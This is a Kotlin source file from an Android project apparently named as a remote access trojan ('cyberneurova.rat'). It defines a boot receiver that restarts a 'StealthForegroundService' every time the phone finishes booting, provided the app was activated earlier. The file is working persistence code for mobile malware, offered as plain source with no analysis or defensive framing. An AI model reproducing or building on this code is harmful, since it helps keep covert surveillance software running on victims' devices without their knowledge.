package com.cyberneurova.rat.receivers

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import com.cyberneurova.rat.core.ConfigManager
import com.cyberneurova.rat.services.StealthForegroundService

class BootReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            // Initialize ConfigManager to check if app should be active
            ConfigManager.init(context)

            // If the app was previously activated, restart the service
            if (ConfigManager.isActive()) {
                val serviceIntent = Intent(context, StealthForegroundService::class.java)
                
                // For Android 8.0+, startForegroundService is recommended
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    context.startForegroundService(serviceIntent)
                } else {
                    context.startService(serviceIntent)
                }
            }
        }
    }
}
